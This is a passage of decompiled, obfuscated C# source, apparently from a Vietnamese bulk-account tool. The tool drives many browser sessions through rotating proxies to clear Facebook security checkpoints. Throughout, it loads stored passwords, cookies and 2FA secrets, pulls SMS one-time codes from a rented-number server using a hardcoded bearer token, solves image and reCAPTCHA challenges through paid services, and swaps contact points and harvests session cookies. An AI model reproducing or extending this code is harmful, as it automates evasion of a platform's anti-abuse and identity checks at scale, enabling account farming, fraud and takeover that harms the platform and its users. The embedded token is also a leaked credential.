				d182BC.httpRequest_0.AddHeader("Authorization", "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJkYXRhIjp7Im5hbWUiOiJ0cnVuZyJ9LCJpYXQiOjE2ODkxMzQyNDAsImV4cCI6MTc1MTM0MjI0MH0.OLkU8vhwi67BIiqMS2Dvg4Tg_ly0baN7SREuY1m1XWU");
				string json = d182BC.DEA5CE91("http://14.225.255.45:3003/otp?brand=facebook&phone_number=" + C435E788);
				JObject jObject = JObject.Parse(json);
				foreach (JToken item in (IEnumerable<JToken>)(jObject["data"]!))
				{
					string text2 = item["msgdata"]!.ToString();
					if (!(CE9B9C12 == ""))
					{
						if (!(CE9B9C12 == "pt_PT") || !text2.Contains("teu código"))
						{
							if (!(CE9B9C12 == "hi_IN") || !text2.Contains("प\u0941ष\u094dट\u093fकरण क\u094bड"))
							{
								if (!(CE9B9C12 == "th_TH") || !text2.Contains("รห\u0e31สย\u0e37นย\u0e31น"))
								{
									if (!(CE9B9C12 == "lo_LA") || !text2.Contains("confirmation"))
									{
										if (!(CE9B9C12 == "ja_JP") || !text2.Contains("証コード"))
										{
											if (!(CE9B9C12 == "vi_VN") || !text2.Contains("của bạn"))
											{
												if (CE9B9C12 == "zh_TW" && text2.Contains("確認碼"))
												{
													text = Regex.Match(text2, "\\d+").Value;
													break;
												}
												continue;
											}
											text = Regex.Match(text2, "\\d+").Value;
											break;
										}
										text = Regex.Match(text2, "\\d+").Value;
										break;
									}
									text = Regex.Match(text2, "\\d+").Value;
									break;
								}
								text = Regex.Match(text2, "\\d+").Value;
								break;
							}
							text = Regex.Match(text2, "\\d+").Value;
							break;
						}
						text = Regex.Match(text2, "\\d+").Value;
						break;
					}
					text = Regex.Match(text2, "\\d+").Value;
					break;
				}
				if (text != "")
				{
					lock (ACBB548A)
					{
						GClass21.smethod_0("configCheckpoint").method_6("otpSuccess", GClass21.smethod_0("configCheckpoint").method_4("otpSuccess") + 1);
					}
					return text;
				}
			}
			catch
			{
			}
			Thread.Sleep(3000);
		}
		return text;
	}

	private void FB9AF0B1()
	{
		bool_2 = true;
		try
		{
			if (!GClass21.smethod_0("configCheckpoint").method_5("ckbPhone") || GClass21.smethod_0("configCheckpoint").method_4("typeSim") != 37)
			{
				goto IL_0071;
			}
			method_143();
			if (dictionary_26.Count != 0)
			{
				goto IL_0071;
			}
			GClass24.A83252B5("Hết sđt, vui lòng thêm!", 2);
			goto end_IL_0007;
			IL_0071:
			list_4 = GClass21.smethod_0("configCheckpoint").method_1("txtLanguage").Split(new char[1] { ',' }, StringSplitOptions.RemoveEmptyEntries)
				.ToList();
			string string_0 = GClass21.smethod_3();
			int int_0 = GClass21.smethod_0("configGeneral").method_4("nudInteractThread", 3);
			B793048A = method_16(ref int_0);
			if (B793048A != null && B793048A.Count == 0)
			{
				GClass24.A83252B5("Proxy không đủ, vui lòng cấu hình lại!", 2);
				return;
			}
			List<int> list_0 = new List<int>();
			for (int i = 0; i < int_0; i++)
			{
				list_0.Add(0);
			}
			method_105("start");
			if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
			{
				method_8();
			}
			E638E032.smethod_4(E0B0C4B5: false);
			int int_1 = 0;
			bool bool_0 = false;
			list_3 = GClass21.smethod_0("configCheckpoint").method_3("lstHotmail");
			this.int_0 = 0;
			F0242F09 = new List<Thread>();
			new Thread((ThreadStart)delegate
			{
				try
				{
					if (E638E032.smethod_3())
					{
						method_105("stop");
						return;
					}
					if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 8 && GClass21.smethod_0("configGeneral").method_4("typeRunXproxy") == 1)
					{
						for (int j = 0; j < B793048A.Count; j++)
						{
							(B793048A[j] as Class11).method_0();
						}
					}
					if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") == 14)
					{
						for (int k = 0; k < this.list_0.Count; k++)
						{
							this.list_0[k].method_2();
						}
					}
					if (GClass21.smethod_0("configCheckpoint").method_5("ckbPhone") && GClass21.smethod_0("configCheckpoint").method_4("typeSim") == 37)
					{
						string string_ = "";
						lock (object_5)
						{
							if (dictionary_26.Count == 0)
							{
								E638E032.smethod_4(E0B0C4B5: true);
							}
							else
							{
								string_ = dictionary_26.First().Key;
								int_0 = dictionary_26[string_];
								dictionary_26.Remove(string_);
							}
						}
						int num = 0;
						while (num < E2353C8F.Rows.Count && !E638E032.smethod_3())
						{
							if (Convert.ToBoolean(E2353C8F.Rows[num].Cells["cChose"].Value))
							{
								if (F0242F09.Count < int_0)
								{
									if (E638E032.smethod_3())
									{
										break;
									}
									int int_3 = num++;
									if (int_3 > 0)
									{
										GClass6.smethod_47(0.1);
									}
									Thread thread = new Thread((ThreadStart)delegate
									{
										int fEA55F2 = GClass6.C7B1A699(ref list_0);
										try
										{
											DE845F0E(int_3, fEA55F2, string_0, string_);
											GClass6.smethod_52(ref list_0, fEA55F2);
											method_127(int_3, "cChose", false);
										}
										catch (Exception ex2)
										{
											if (ex2.ToString().Contains("Thread was being aborted."))
											{
												GClass6.smethod_52(ref list_0, fEA55F2);
												method_127(int_3, "cChose", false);
											}
										}
									});
									F0242F09.Add(thread);
									thread.Name = int_3.ToString();
									thread.Start();
								}
								else
								{
									if (E638E032.smethod_3())
									{
										break;
									}
									for (int l = 0; l < F0242F09.Count; l++)
									{
										F0242F09[l].Join();
										F0242F09.RemoveAt(l--);
									}
									lock (object_5)
									{
										if (dictionary_26.Count == 0)
										{
											E638E032.smethod_4(E0B0C4B5: true);
										}
										else
										{
											string_ = dictionary_26.First().Key;
											int_0 = dictionary_26[string_];
											dictionary_26.Remove(string_);
										}
									}
								}
							}
							else
							{
								num++;
							}
							if (E638E032.smethod_3())
							{
								break;
							}
						}
					}
					else
					{
						int num2 = 0;
						while (num2 < E2353C8F.Rows.Count && !E638E032.smethod_3())
						{
							if (!Convert.ToBoolean(E2353C8F.Rows[num2].Cells["cChose"].Value))
							{
								num2++;
								goto IL_06c7;
							}
							if (F0242F09.Count < int_0)
							{
								if (E638E032.smethod_3())
								{
									break;
								}
								int int_2 = num2++;
								if (int_2 > 0)
								{
									GClass6.smethod_47(0.1);
								}
								Thread thread2 = new Thread((ThreadStart)delegate
								{
									int fEA55F = GClass6.C7B1A699(ref list_0);
									try
									{
										DE845F0E(int_2, fEA55F, string_0, "");
										GClass6.smethod_52(ref list_0, fEA55F);
										method_127(int_2, "cChose", false);
									}
									catch (Exception ex)
									{
										if (ex.ToString().Contains("Thread was being aborted."))
										{
											GClass6.smethod_52(ref list_0, fEA55F);
											method_127(int_2, "cChose", false);
										}
									}
								});
								F0242F09.Add(thread2);
								thread2.Name = int_2.ToString();
								thread2.Start();
								goto IL_06c7;
							}
							if (E638E032.smethod_3())
							{
								break;
							}
							if (GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") != 1 && GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp") != 2)
							{
								for (int m = 0; m < F0242F09.Count; m++)
								{
									if (!F0242F09[m].IsAlive)
									{
										F0242F09.RemoveAt(m--);
									}
								}
								goto IL_06c7;
							}
							for (int n = 0; n < F0242F09.Count; n++)
							{
								F0242F09[n].Join();
								F0242F09.RemoveAt(n--);
							}
							if (E638E032.smethod_3())
							{
								break;
							}
							Interlocked.Increment(ref int_1);
							if (int_1 < GClass21.smethod_0("configGeneral").method_4("ip_nudChangeIpCount", 1))
							{
								goto IL_06c7;
							}
							for (int num3 = 0; num3 < 3; num3++)
							{
								bool_0 = GClass6.smethod_60(GClass21.smethod_0("configGeneral").method_4("ip_iTypeChangeIp"), GClass21.smethod_0("configGeneral").method_4("typeDcom"), GClass21.smethod_0("configGeneral").method_1("ip_txtProfileNameDcom"), GClass21.smethod_0("configGeneral").method_1("txtUrlHilink"), GClass21.smethod_0("configGeneral").method_4("ip_cbbHostpot"), GClass21.smethod_0("configGeneral").method_1("ip_txtNordVPN"));
								if (bool_0)
								{
									break;
								}
							}
							if (bool_0)
							{
								int_1 = 0;
								goto IL_06c7;
							}
							GClass24.A83252B5("Không thê\u0309 đô\u0309i ip!", 2);
							goto end_IL_0001;
							IL_06c7:
							if (E638E032.smethod_3())
							{
								break;
							}
						}
					}
					for (int num4 = 0; num4 < F0242F09.Count; num4++)
					{
						F0242F09[num4].Join();
					}
					end_IL_0001:;
				}
				catch (Exception exception_2)
				{
					GClass6.smethod_56(null, exception_2);
				}
				D5AC0A24();
				GClass21.smethod_0("configCheckpoint").method_7("lstHotmail", list_3);
				GClass21.smethod_2("configCheckpoint");
				method_105("stop");
				method_9();
				bool_2 = false;
			}).Start();
			end_IL_0007:;
		}
		catch (Exception exception_)
		{
			GClass6.smethod_56(null, exception_);
			bool_2 = false;
		}
	}

	private void DE845F0E(int int_3, int FEA55F97, string B9A82CB0, string A5382439)
	{
		string string_ = "";
		A00DA00E a00DA00E = null;
		int num = 0;
		bool flag = false;
		string string_2 = "";
		int int_4 = 0;
		Class11 EAAA = null;
		Class10 class10_ = null;
		GClass4 gclass4_ = null;
		A33C3A1C AB38119B = null;
		string text = method_132(int_3, "cUid");
		string text2 = method_132(int_3, "cId");
		string eCA5A53F = method_132(int_3, "cEmail");
		string text3 = method_132(int_3, "cPassMail");
		string string_3 = method_132(int_3, "cOAuth2");
		string string_4 = method_132(int_3, "cFa2");
		string string_5 = method_132(int_3, "cPassword");
		string text4 = method_132(int_3, "cCookies");
		string bBABFCAB = method_132(int_3, "cToken");
		string text5 = method_132(int_3, "cUseragent");
		if (text == "")
		{
			text = Regex.Match(text4, "c_user=(\\d+)").Groups[1].Value;
		}
		int c3BA2A8E = 0;
		if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGioiHanThoiGianChayTaiKhoan"))
		{
			c3BA2A8E = E638E032.random_0.Next(GClass21.smethod_0("configInteractGeneral").method_4("nudThoiGianChayTaiKhoanFrom"), GClass21.smethod_0("configInteractGeneral").method_4("nudThoiGianChayTaiKhoanTo") + 1);
		}
		new D49647B7(Thread.CurrentThread, c3BA2A8E);
		if (E638E032.smethod_3())
		{
			method_123(int_3, string_2 + GClass18.EB2AF72C("Đã dừng!"));
		}
		else if (!D98E5B22(int_3, ref string_, ref int_4, ref string_2, ref EAAA, ref class10_, ref gclass4_, ref AB38119B))
		{
			if (E638E032.smethod_3())
			{
				method_123(int_3, string_2 + GClass18.EB2AF72C("Đã dừng!"));
			}
		}
		else if (E638E032.smethod_3())
		{
			method_123(int_3, string_2 + GClass18.EB2AF72C("Đã dừng!"));
		}
		else
		{
			try
			{
				method_123(int_3, string_2 + GClass18.EB2AF72C("Chờ đến lượt..."));
				lock (object_0)
				{
					if (int_0 > 0)
					{
						int num2 = E638E032.random_0.Next(GClass21.smethod_0("configGeneral").method_4("nudDelayOpenChromeFrom", 1), GClass21.smethod_0("configGeneral").method_4("nudDelayOpenChromeTo", 1) + 1);
						if (num2 > 0)
						{
							int tickCount = Environment.TickCount;
							while ((Environment.TickCount - tickCount) / 1000 - num2 < 0)
							{
								method_123(int_3, string_2 + GClass18.EB2AF72C("Mở tri\u0300nh duyê\u0323t sau") + " {time}s...".Replace("{time}", (num2 - (Environment.TickCount - tickCount) / 1000).ToString()));
								GClass6.smethod_47(0.5);
								if (!E638E032.smethod_3())
								{
									continue;
								}
								method_123(int_3, string_2 + GClass18.EB2AF72C("Đã dừng!"));
								goto IL_3186;
							}
						}
					}
					else
					{
						int_0++;
					}
				}
				method_123(int_3, string_2 + GClass18.EB2AF72C("Đang mơ\u0309 tri\u0300nh duyê\u0323t..."));
				string text6 = "";
				if (B9A82CB0 != "" && text != "")
				{
					text6 = B9A82CB0 + "\\" + text;
				}
				if (!GClass21.smethod_0("configInteractGeneral").method_5("ckbCreateProfile"))
				{
					text6 = "";
				}
				string text7 = "data:,";
				Point point_;
				Point point_2;
				if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
				{
					if (text7 == "")
					{
						point_ = new Point(-1000, 0);
						point_2 = new Point(GClass21.smethod_0("configGeneral").method_4("nudWidthChrome") + 16, GClass21.smethod_0("configGeneral").method_4("nudHeighChrome") + 132);
					}
					else
					{
						point_ = new Point(-1000, 0);
						point_2 = new Point(GClass21.smethod_0("configGeneral").method_4("nudWidthChrome") + 33, GClass21.smethod_0("configGeneral").method_4("nudHeighChrome") + 39);
					}
				}
				else
				{
					point_ = GClass6.smethod_51(FEA55F97, GClass21.smethod_0("configGeneral").method_4("cbbColumnChrome", 3), GClass21.smethod_0("configGeneral").method_4("cbbRowChrome", 2));
					point_2 = GClass6.A9BF321D(GClass21.smethod_0("configGeneral").method_4("cbbColumnChrome", 3), GClass21.smethod_0("configGeneral").method_4("cbbRowChrome", 2));
				}
				a00DA00E = new A00DA00E
				{
					Boolean_7 = true,
					int_0 = int_3,
					Boolean_2 = false,
					String_0 = text5,
					String_1 = text6,
					Point_0 = point_2,
					Point_1 = point_,
					String_9 = string_,
					Int32_1 = int_4,
					A993D784 = text7
				};
				a00DA00E.CCBDF700 = int_3;
				a00DA00E.String_2 = text2;
				a00DA00E.D21BA33B = text;
				a00DA00E.String_3 = string_5;
				a00DA00E.String_4 = string_4;
				a00DA00E.String_5 = text4;
				a00DA00E.BBABFCAB = bBABFCAB;
				a00DA00E.ECA5A53F = eCA5A53F;
				a00DA00E.String_6 = text3;
				a00DA00E.String_7 = string_3;
				if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
				{
					a00DA00E.Double_0 = 0.8;
				}
				if (E638E032.smethod_3())
				{
					method_123(int_3, string_2 + GClass18.EB2AF72C("Đã dừng!"));
				}
				else
				{
					int num3 = 0;
					while (true)
					{
						var (flag2, text8) = a00DA00E.method_0();
						string text9;
						if (flag2)
						{
							if (!GClass21.smethod_0("configGeneral").method_5("ckbKhongCheckIP") && !a00DA00E.method_117())
							{
								a00DA00E.method_31();
								num3++;
								if (num3 >= 3)
								{
									method_123(int_3, string_2 + GClass18.EB2AF72C("Lỗi kết nối proxy!"));
									break;
								}
								continue;
							}
							if (GClass21.smethod_0("configGeneral").method_5("ckbAddChromeIntoForm"))
							{
								if (text7 != "")
								{
									fViewChrome.A43A6387.F5911319(a00DA00E.int_0, a00DA00E.Point_0.X - 33, a00DA00E.Point_0.Y - 39);
									fViewChrome.A43A6387.method_0(a00DA00E.E9313927.MainWindowHandle, a00DA00E.int_0, a00DA00E.Point_0.X, a00DA00E.Point_0.Y);
								}
								else
								{
									fViewChrome.A43A6387.F5911319(a00DA00E.int_0, a00DA00E.Point_0.X - 16, a00DA00E.Point_0.Y - 132);
									fViewChrome.A43A6387.method_0(a00DA00E.E9313927.MainWindowHandle, a00DA00E.int_0, a00DA00E.Point_0.X + 17, a00DA00E.Point_0.Y, -10, -125);
								}
							}
							text9 = "https://www.facebook.com/";
							if (GClass21.smethod_0("configInteractGeneral").method_4("typeBrowserLogin") == 0)
							{
								text9 = "https://m.facebook.com/";
							}
							else if (GClass21.smethod_0("configInteractGeneral").method_4("typeBrowserLogin") == 2)
							{
								text9 = "https://mbasic.facebook.com";
							}
							if (!(text6.Trim() != ""))
							{
								goto IL_08ee;
							}
							if (a00DA00E.C3250D05() != 3)
							{
								a00DA00E.method_59(3);
							}
							if (a00DA00E.method_13().Contains("1501092823525282"))
							{
								num = 2;
							}
							else
							{
								method_123(int_3, string_2 + "Check login...");
								num = a00DA00E.D2B02E36(text9);
								switch (num)
								{
								case 8:
									method_123(int_3, string_2 + GClass18.EB2AF72C("Novery!"));
									goto end_IL_01c9;
								case -3:
									a00DA00E.GEnum2_0 = GEnum2.A63A5505;
									method_123(int_3, string_2 + GClass29.E8A75A9A(a00DA00E.GEnum2_0));
									goto end_IL_01c9;
								case -2:
									a00DA00E.GEnum2_0 = GEnum2.const_1;
									method_123(int_3, string_2 + GClass29.E8A75A9A(a00DA00E.GEnum2_0));
									goto end_IL_01c9;
								case 1:
									flag = true;
									a00DA00E.bool_8 = true;
									goto default;
								default:
									method_123(int_3, string_2 + $"Check login: {num}...");
									goto IL_08ee;
								case 2:
									break;
								}
								a00DA00E.GEnum2_0 = GEnum2.E0B2481F;
								method_124(int_3, GClass18.EB2AF72C("Checkpoint"));
							}
							goto IL_0d42;
						}
						method_123(int_3, string_2 + GClass18.EB2AF72C("Lỗi mở trình duyệt!") + ((text8 != "") ? (" (" + text8 + ")") : ""));
						break;
						IL_0d42:
						if (num != 2)
						{
							break;
						}
						if (GClass21.smethod_0("configInteractGeneral").method_5("ckbGetCookie") || text4 == "")
						{
							text4 = a00DA00E.method_35();
							if (text4 != "")
							{
								A5325FBA(int_3, "cCookies", text4, "cookie1");
							}
						}
						string text10 = "";
						if (a00DA00E.method_13().Contains("checkpoint/disabled"))
						{
							method_123(int_3, string_2 + "Vô hiệu hóa!");
							method_124(int_3, "Checkpoint: vhh");
							method_134(int_3, 1);
							break;
						}
						if (a00DA00E.C3250D05() != 3)
						{
							a00DA00E.method_59(3);
						}
						if (!a00DA00E.method_13().Contains("1501092823525282"))
						{
							method_50(a00DA00E, int_3, string_2);
							if (!method_130(int_3).StartsWith("Checkpoint: 282"))
							{
								break;
							}
						}
						method_124(int_3, "Checkpoint: 282");
						a00DA00E.B33FF529("vi_VN");
						string text11 = a00DA00E.method_13();
						if (text11.Contains("checkpoint/disabled"))
						{
							method_123(int_3, string_2 + "Vô hiệu hóa!");
							method_124(int_3, "Checkpoint: vhh");
							method_134(int_3, 1);
							break;
						}
						if (text11.Contains("828281030927956"))
						{
							method_123(int_3, string_2 + "Checkpoint 956!");
							method_124(int_3, "Checkpoint: 956");
							method_134(int_3, 1);
							break;
						}
						if (a00DA00E.method_28("#m_login_email"))
						{
							method_123(int_3, string_2 + "CheckPoint");
							C68154AC.smethod_9(text2, "ghiChu", "CheckPoint");
							break;
						}
						if (GClass21.smethod_0("configCheckpoint").method_5("ckbSwitch282To956"))
						{
							if (a00DA00E.method_106())
							{
								method_123(int_3, string_2 + "Đa\u0301 282->956 tha\u0300nh công!");
								break;
							}
							a00DA00E.method_59(3);
						}
						int num4 = GClass21.smethod_0("configCheckpoint").method_4("typeSim");
						int num5 = 0;
						int num6 = 3;
						int num7 = 0;
						int num8 = 1;
						int num9 = 0;
						int num10 = GClass21.smethod_0("configCheckpoint").method_4("nudLimitCountGetPhone", 3);
						string text12 = "";
						if (GClass21.smethod_0("configCheckpoint").method_5("ckbLanguage"))
						{
							lock (list_4)
							{
								if (list_4.Count == 0)
								{
									list_4 = GClass21.smethod_0("configCheckpoint").method_1("txtLanguage").Split(new char[1] { ',' }, StringSplitOptions.RemoveEmptyEntries)
										.ToList();
								}
								if (list_4.Count > 0)
								{
									text12 = list_4.First();
									list_4.Remove(text12);
									text12 = text12.Trim();
								}
							}
						}
						string text13 = "";
						string text14 = "";
						string text15 = "";
						int num11 = GClass21.smethod_0("configCheckpoint").method_4("cbbTypeMail");
						List<string> list = GClass21.smethod_0("configCheckpoint").method_3("lstMailDomain");
						if (GClass21.smethod_0("configCheckpoint").method_5("ckbAddMail") && num11 == 1 && list.Count == 0)
						{
							break;
						}
						string input = "";
						if (list.Count > 0)
						{
							input = list.OrderBy((string string_0) => Guid.NewGuid()).First();
						}
						List<string> list2 = GClass21.smethod_0("configCheckpoint").method_3("lstDomain");
						if (GClass21.smethod_0("configCheckpoint").method_5("ckbAddMail") && num11 == 2 && list2.Count == 0)
						{
							break;
						}
						string text16 = "";
						if (list2.Count > 0)
						{
							text16 = list2.OrderBy((string string_0) => Guid.NewGuid()).First();
						}
						string text17 = "";
						int num12 = 0;
						int num13 = 1;
						int tickCount2 = Environment.TickCount;
						int num14 = 600000;
						List<string> list3 = new List<string>();
						while (!a00DA00E.method_4())
						{
							string text18;
							string text19;
							if (!a00DA00E.method_3())
							{
								text18 = a00DA00E.method_5();
								if (!(a00DA00E.D817272A(0.0, new List<string> { "[href*=\"/help/contact/571927962827151\"]", "[href*=\"/help/177066345680802\"]" }) != "") && !text18.Contains("/help/contact/571927962827151") && !text18.Contains("/help/177066345680802"))
								{
									text19 = a00DA00E.D817272A(0.0, new List<string>
									{
										"[name=\"action_proceed\"]", "#captcha", "[name=\"code\"]", "[name=\"contact_point\"]", "[name=\"action_resend_code\"]", "#mobile_image_data", "[type=\"radio\"][name=\"contact_point_index\"]", "#m_login_email", "[name=\"action_set_contact_point\"]", "[name=\"action_acknowledge_hacked_disabled_review\"]",
										"[href=\"/\"]", "[action*=\"/login/device-based/update-nonce/\"]", "[href^=\"/a/nux/wizard/nav.php\"]"
									});
									string text20 = text19;
									string text21 = text20;
									uint num15 = Class145.AE114F16(text21);
									if (num15 <= 1360473598)
									{
										if (num15 <= 497805364)
										{
											if (num15 != 274197922)
											{
												if (num15 != 316192501)
												{
													if (num15 == 497805364 && text21 == "[name=\"action_set_contact_point\"]")
													{
														goto IL_24ca;
													}
												}
												else if (text21 == "[type=\"radio\"][name=\"contact_point_index\"]")
												{
													if (a00DA00E.method_28("[name=\"action_use_different_phone\"]"))
													{
														a00DA00E.F51C9FAA("[name=\"action_use_different_phone\"]");
														goto IL_2790;
													}
													method_123(int_3, string_2 + GClass18.EB2AF72C("Fb gửi otp về sđt cũ!"));
													A5325FBA(int_3, "cStatus282", "Phone Old-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss"), "status282");
													break;
												}
											}
											else if (text21 == "[action*=\"/login/device-based/update-nonce/\"]")
											{
												a00DA00E.F51C9FAA("[action*=\"/login/device-based/update-nonce/\"] [type=\"submit\"]");
												goto IL_2790;
											}
										}
										else
										{
											if (num15 != 727958748)
											{
												if (num15 != 1271762771)
												{
													if (num15 != 1360473598 || !(text21 == "[name=\"code\"]"))
													{
														goto IL_2605;
													}
													if (a00DA00E.C3250D05() != num13)
													{
														a00DA00E.method_59(num13);
													}
													else if (text15 == "" && text17 == "")
													{
														a00DA00E.F51C9FAA("[name=\"action_unset_contact_point\"],[name=\"get_another_code\"]");
														a00DA00E.method_40(2.0);
													}
													else
													{
														num7++;
														if (num4 == 37 && num7 > 1)
														{
															string text22 = a00DA00E.D817272A(0.0, new List<string> { "[name=\"action_unset_contact_point\"]", "[name=\"get_another_code\"]" });
															if (text22 == "[name=\"action_unset_contact_point\"]")
															{
																num7 = 0;
															}
															a00DA00E.F51C9FAA(text22);
														}
														else
														{
															method_123(int_3, string_2 + GClass18.EB2AF72C("Đang lấy otp..."));
															string text23 = "";
															if (text15 == "" && text17 != "")
															{
																switch (num11)
																{
																case 0:
																	text23 = F2AFC01F.GetOtpFromEmail(5, text17, text3, string_3, 90, "", "");
																	if (text23 == "fail")
																	{
																		num7 = num8;
																		text23 = "";
																	}
																	break;
																case 1:
																	text23 = F2AFC01F.smethod_0(5, input, text17);
																	break;
																case 2:
																	text23 = F2AFC01F.E0853D99(5, text17, 120, "", "");
																	break;
																}
															}
															else if (num4 == 37)
															{
																text15 = text15.Replace("+1", "").Replace("+84", "");
																text23 = D61FBF2D(a00DA00E, text12, text15, GClass21.smethod_0("configCheckpoint").method_4("nudTime") / num8);
															}
															else
															{
																text15 = text15.Replace("+1", "").Replace("+84", "");
																text23 = GClass2.smethod_56(num4, GClass21.smethod_0("configCheckpoint").method_1("txtApiPhone_" + num4), text14, text15, GClass21.smethod_0("configCheckpoint").method_4("nudTime") / num8);
															}
															if (text23.Trim() != "" && !list3.Contains(text23))
															{
																list3.Add(text23);
																a00DA00E.D4AB1315("[name=\"code\"]", text23);
																a00DA00E.method_40(1.0);
																a00DA00E.F51C9FAA("[name=\"action_submit_code\"][value]");
															}
															else if (num7 >= num8)
															{
																string text24 = a00DA00E.D817272A(0.0, new List<string> { "[name=\"action_unset_contact_point\"]", "[name=\"get_another_code\"]" });
																if (text24 == "[name=\"action_unset_contact_point\"]")
																{
																	num7 = 0;
																}
																a00DA00E.F51C9FAA(text24);
															}
															else
															{
																a00DA00E.F51C9FAA("[name=\"action_resend_code\"]");
															}
														}
													}
												}
												else
												{
													if (!(text21 == "#mobile_image_data"))
													{
														goto IL_2605;
													}
													if (text17 != "")
													{
														A5325FBA(int_3, "cEmail", text17, "email");
														A5325FBA(int_3, "cPassMail", text3, "passmail");
														method_127(int_3, "cMailRecovery", "");
														text17 = "";
													}
													if (a00DA00E.C3250D05() != num13)
													{
														a00DA00E.method_59(num13);
													}
													else
													{
														if (a00DA00E.method_121())
														{
															method_124(int_3, "Live");
															method_123(int_3, "Unlock checkpoint success!");
															method_134(int_3, 2);
															break;
														}
														if (a00DA00E.method_5().Contains("/help/159096464162185"))
														{
															method_123(int_3, string_2 + GClass18.EB2AF72C("Fb yêu cầu giấy tờ tùy thân!"));
															int num16 = method_19(a00DA00E, a00DA00E.method_5());
															A5325FBA(int_3, "cStatus282", "Image (CMT)-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num16 == -1) ? "" : $"-{num16} ngày"), "status282");
															break;
														}
														if (!GClass21.smethod_0("configCheckpoint").method_5("ckbImage"))
														{
															int num17 = method_19(a00DA00E, a00DA00E.method_5());
															method_123(int_3, string_2 + GClass18.EB2AF72C("Fb yêu cầu gửi ảnh!"));
															A5325FBA(int_3, "cStatus282", "Image-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num17 == -1) ? "" : $"-{num17} ngày"), "status282");
															break;
														}
														if (!method_145(int_3, string_2, a00DA00E, text))
														{
															break;
														}
													}
												}
												goto IL_2790;
											}
											if (text21 == "#m_login_email")
											{
												method_123(int_3, string_2 + GClass18.EB2AF72C("Unlock 282 thất bại (1)!"));
												break;
											}
										}
										goto IL_2605;
									}
									if (num15 <= 2474090368u)
									{
										if (num15 != 1461002028)
										{
											if (num15 != 1736780390)
											{
												if (num15 != 2474090368u || !(text21 == "#captcha"))
												{
													goto IL_2605;
												}
												if (!GClass21.smethod_0("configCheckpoint").method_5("ckbCaptcha"))
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Fb yêu cầu giải captcha!"));
													int num18 = method_19(a00DA00E, a00DA00E.method_5());
													A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num18 == -1) ? "" : $"-{num18} ngày"), "status282");
													break;
												}
												num5++;
												if (num5 > num6)
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Giải captcha thất bại!"));
													int num19 = method_19(a00DA00E, a00DA00E.method_5());
													A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num19 == -1) ? "" : $"-{num19} ngày"), "status282");
													break;
												}
												method_123(int_3, string_2 + GClass18.EB2AF72C("Đang giải captcha..."));
												int num20 = GClass21.smethod_0("configCheckpoint").method_4("typeCaptcha");
												string eCB = GClass21.smethod_0("configCheckpoint").method_1("txtCaptcha_" + num20);
												string text25 = "";
												switch (a00DA00E.D817272A(0.0, new List<string> { "#captcha-recaptcha", "#captcha > img", "#arkose-captcha" }))
												{
												case "#captcha > img":
												{
													string text26 = a00DA00E.EC39B39B("GetBase64Captcha");
													if (text26 != "")
													{
														text25 = GClass2.smethod_0(num20, eCB, text26);
													}
													else
													{
														text10 = a00DA00E.method_16("return document.querySelector('#captcha_persist_data').value").ToString();
														if (num20 != 4 || !(text10 != ""))
														{
															a00DA00E.method_14("https://m.facebook.com");
															break;
														}
														a00DA00E.F51C9FAA("[onclick^=\"new Audio\"]");
														text25 = EFB30E90.smethod_1(eCB, text10);
													}
													if (text25 != "")
													{
														a00DA00E.D4AB1315("#captcha_response", text25);
														a00DA00E.method_40(1.0);
														a00DA00E.method_23("#captcha_response");
														a00DA00E.method_40(1.0);
													}
													else
													{
														a00DA00E.F49F5326();
													}
													break;
												}
												case "#captcha-recaptcha":
												{
													if (!GClass21.smethod_0("configCheckpoint").method_5("ckbSkipRecaptcha"))
													{
														text25 = GClass2.D2A69216(num20, eCB);
														if (text25 == "")
														{
															a00DA00E.F49F5326();
															break;
														}
														a00DA00E.method_22("#captcha_response", text25);
														a00DA00E.method_40(1.0);
														a00DA00E.F51C9FAA("[name=\"action_submit_bot_captcha_response\"]");
														a00DA00E.D38FD12D("#captcha", 10);
														break;
													}
													method_123(int_3, string_2 + GClass18.EB2AF72C("Recaptcha!"));
													int num22 = method_19(a00DA00E, a00DA00E.method_5());
													A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num22 == -1) ? "" : $"-{num22} ngày"), "status282");
													goto end_IL_01c9;
												}
												case "#arkose-captcha":
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("FunCaptcha!"));
													int num23 = method_19(a00DA00E, a00DA00E.method_5());
													A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num23 == -1) ? "" : $"-{num23} ngày"), "status282");
													goto end_IL_01c9;
												}
												default:
												{
													method_123(int_3, string_2 + GClass18.EB2AF72C("Giải captcha thất bại!"));
													int num21 = method_19(a00DA00E, a00DA00E.method_5());
													A5325FBA(int_3, "cStatus282", "Captcha-" + DateTime.Now.ToString("dd/MM/yyyy HH:mm:ss") + ((num21 == -1) ? "" : $"-{num21} ngày"), "status282");
													goto end_IL_01c9;
												}
												}
											}
											else
											{
												if (!(text21 == "[name=\"contact_point\"]"))
												{
													goto IL_2605;
												}
												if (a00DA00E.method_121())
												{
													method_124(int_3, "Live");
													method_123(int_3, "Unlock checkpoint success!");
													method_134(int_3, 2);
													break;
												}
												if (a00DA00E.C3250D05() != num13)
												{
													a00DA00E.method_59(num13);
												}
												else
												{
